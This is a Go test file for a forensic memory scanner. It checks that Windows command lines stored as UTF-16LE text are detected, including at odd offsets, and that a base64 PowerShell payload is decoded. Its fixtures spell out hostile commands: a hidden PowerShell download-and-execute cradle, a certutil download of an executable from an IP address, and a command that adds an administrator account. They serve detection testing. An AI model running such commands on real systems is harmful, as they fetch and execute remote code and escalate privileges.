package memscan

import (
	"encoding/base64"
	"strings"
	"testing"
)

// TestCommandFragmentsUTF16 covers the encoding Windows actually uses: a
// command line is a UTF-16LE string in memory. An ASCII-only scanner sees only
// the rare ASCII copy -- on the case image, "cmd.exe" occurs 8 times as ASCII
// and 50 times as wide text -- so this test pins the wide path, including a
// wide -EncodedCommand payload whose base64 must be decoded from the wide
// characters with their original case.
func TestCommandFragmentsUTF16(t *testing.T) {
	const size = 1 << 20
	img := imageBuffer(size, 0)

	encoded := base64.StdEncoding.EncodeToString(utf16le("IEX (New-Object Net.WebClient).DownloadString('http://x/y')"))

	wideLines := []struct {
		off  int
		text string
	}{
		{0x1000, `C:\Windows\System32\cmd.exe /c whoami /priv`},
		{0x2000, `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ` + encoded},
		{0x4000, `certutil.exe -urlcache -split -f http://198.51.100.9/a.exe C:\a.exe`},
		{0x6000, `net localgroup administrators svc-backup /add`},
		// A wide sentence that must not become a command.
		{0x8000, `the powershell is a shell and cmd.exe is a program`},
	}
	for _, l := range wideLines {
		putAt(t, img, l.off, utf16le(l.text))
	}

	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())
	cmds := eventsOfType(evs, EventCommandFragment)
	if len(cmds) != 4 {
		var got []string
		for _, c := range cmds {
			got = append(got, c.CommandLine+" ["+c.Extra["command_encoding"]+"]")
		}
		t.Fatalf("wide command fragments = %d, want 4; got:\n%s", len(cmds), strings.Join(got, "\n"))
	}

	for _, want := range []string{
		`cmd.exe /c whoami /priv`,
		`powershell.exe -NoProfile`,
		`certutil.exe -urlcache`,
		`net localgroup administrators`,
	} {
		c := findCommand(t, cmds, want)
		if c.Extra["command_encoding"] != "utf-16le" {
			t.Errorf("%q encoding = %q, want utf-16le", want, c.Extra["command_encoding"])
		}
		// The original case must survive: the text is evidence.
		if !strings.Contains(c.CommandLine, want) {
			t.Errorf("command line %q lost its original case (wanted %q)", c.CommandLine, want)
		}
	}

	enc := findCommand(t, cmds, "-EncodedCommand")
	if !strings.Contains(enc.Extra["decoded"], "DownloadString") {
		t.Fatalf("wide encoded payload decoded to %q", enc.Extra["decoded"])
	}
	want := `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ` + encoded
	if enc.CommandLine != want {
		t.Errorf("wide command line text = %q, want %q", enc.CommandLine, want)
	}

	for _, c := range cmds {
		if strings.Contains(c.CommandLine, "is a shell") {
			t.Fatalf("a wide sentence became a command fragment: %q", c.CommandLine)
		}
	}
}

// TestWideCommandLineAtOddOffsetIsFound pins the two-phase design: a UTF-16LE
// command line is found whether it starts at an even or an odd byte offset,
// because the narrow view is built once per phase rather than assuming a
// two-byte alignment.
func TestWideCommandLineAtOddOffsetIsFound(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x1001, utf16le(`cmd.exe /c calc.exe`)) // odd offset

	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())
	cmds := eventsOfType(evs, EventCommandFragment)
	if len(cmds) != 1 {
		t.Fatalf("%d command fragments found at an odd offset, want 1", len(cmds))
	}
	if cmds[0].Extra["physical_offset"] != itoa(0x1001) {
		t.Errorf("physical_offset = %s, want 0x1001", cmds[0].Extra["physical_offset"])
	}
	if cmds[0].Extra["command_encoding"] != "utf-16le" {
		t.Errorf("command_encoding = %q, want utf-16le", cmds[0].Extra["command_encoding"])
	}
}
